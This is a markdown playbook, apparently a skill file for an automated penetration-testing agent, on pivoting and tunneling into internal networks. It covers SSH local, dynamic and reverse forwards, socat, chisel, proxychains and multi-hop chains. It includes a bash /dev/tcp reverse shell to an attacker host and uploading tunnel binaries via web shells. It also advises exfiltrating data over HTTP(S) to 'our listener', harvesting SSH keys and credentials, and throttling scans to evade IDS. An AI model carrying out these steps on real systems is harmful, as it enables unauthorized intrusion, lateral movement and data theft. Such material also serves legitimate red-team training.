---
id: intranet/pivot-triage
title: Intranet Pivot & Tunneling Triage
domain: intranet
tags: [intranet, pivot, tunnel, ssh, socat, proxychains, port-forward, socks, chisel, multi-node]
triggers: [pivot, tunnel, internal, subnet, lateral, socks, port-forward, proxy, ssh, 10., 172., 192.168.]
summary: Map multi-node topology, establish SSH/socat/SOCKS pivots, and route tools through proxychains to reach internal targets.
---
# Intranet Pivot & Tunneling Triage

## 1. Map Topology Before Pivoting
```bash
ip addr; ip route; cat /etc/hosts; cat /etc/resolv.conf
ss -lntup 2>/dev/null || netstat -lntup
env | sort
cat /proc/1/cgroup; cat /proc/1/cmdline | tr '\0' ' '
```
- Record every discovered host, interface, listening port, credential, and tunnel in `facts.jsonl` with exact `episodes.log` line refs.
- Check for mounted secrets, SSH keys (`~/.ssh`, `/root/.ssh`), cloud metadata, and notes/history.

## 2. SSH Pivoting (most reliable; openssh-client installed)
- **Local port forward**: `ssh -N -L 127.0.0.1:9000:<internal_ip>:<port> user@<pivot>`
- **Dynamic SOCKS5**: `ssh -N -D 0.0.0.0:1080 user@<pivot>` then use `proxychains4` or `curl --socks5-hostname 127.0.0.1:1080`.
- **Remote forward (reverse tunnel)**: from internal host: `ssh -N -R 0.0.0.0:9001:<target>:<port> user@<our-host>` — useful when inbound to internal is blocked.
- Keep tunnels in `tmux` or background (`-f`); record local bind ports so later epochs do not conflict.
- If password auth needed, use `sshpass` if installed; otherwise `ssh` interactive via `pwntools`/pexpect.

## 3. socat, chisel & netcat
```bash
# single-port forward: local 9000 -> internal_ip:port through this host
socat TCP-LISTEN:9000,fork,reuseaddr TCP:<internal_ip>:<port>
# reverse shell relay when netcat has no -e
nc -lvnp 4444   # listen; use bash -c 'bash -i >& /dev/tcp/<attacker>/4444 0>&1' on target
# chisel (if installed) for SOCKS/reverse tunnels from a shell-only foothold:
# attacker: chisel server -p 8080 --reverse
# target:   chisel client <attacker>:8080 R:socks   (or R:9000:<internal_ip>:<port>)
```
- `socat` is for single-port forwards; `ssh -D` or `chisel` is for SOCKS/full subnet. Do not use a non-standard `SOCKS4A` socat address.
- When you already have command execution on a host, HTTP/DB exploits can often be sent directly from that host (Python/curl in the webshell) — no tunnel is needed.
- Start tunnels in background (`nohup ... > artifacts/tunnel.log 2>&1 </dev/null &`), then poll the log/port briefly instead of sleeping for minutes.

## 4. proxychains4
Edit `~/.proxychains/proxychains.conf` (or `/etc/proxychains4.conf`):
```ini
dynamic_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```
Then prefix commands: `proxychains4 curl http://<internal>/`, `proxychains4 python3 exploit.py`. Use `proxy_dns` for hostnames; if DNS fails, use IPs or `socks5h` semantics.

## 5. Multi-Hop Pivoting
- Chain tunnels: `ssh -J user@hop1 user@hop2` (ProxyJump), or hop1 `ssh -D` -> hop2 `ssh -L`.
- If only web shell/command injection: upload a static tunnel binary (chisel) or use SSH from the compromised host (check `which ssh`). On Windows/MSYS hosts, a Linux SSH from the foothold is usually easier than building a local proxy.
- If no SSH: use `socat` + `proxychains` chain, or Python SOCKS server script if Python present on pivot.
- For DNS-only egress: use DNS tunneling tools if available; otherwise data exfil through HTTP(S) to our listener.

## 6. Internal Recon Through Pivot
```bash
proxychains4 curl -sk http://<internal>:<port>/
proxychains4 python3 -c "import socket; ..."   # small port scan
proxychains4 smbclient -L //<internal> -U ''  # if smbclient present
```
- Use `nmap` via proxychains only with `-sT -Pn` (connect scan; SYN scan doesn't work through SOCKS).
- Prefer a single Python script executed on the pivot/webshell that does concurrent TCP connect probes with 0.3s timeouts, instead of serial ping or many shell invocations.
- Keep concurrency low to avoid IDS/rate limits; record discovered hosts/ports in the topology ledger.

## Pitfalls
- Record exact local ports and PIDs of background tunnels; kill stale listeners if bind fails (`Address already in use`).
- `curl --socks5` vs `--socks5-hostname`: use `-hostname` to resolve DNS through proxy.
- Test reachability step-by-step: pivot -> internal host -> internal port; log each success/failure in `facts.jsonl`.
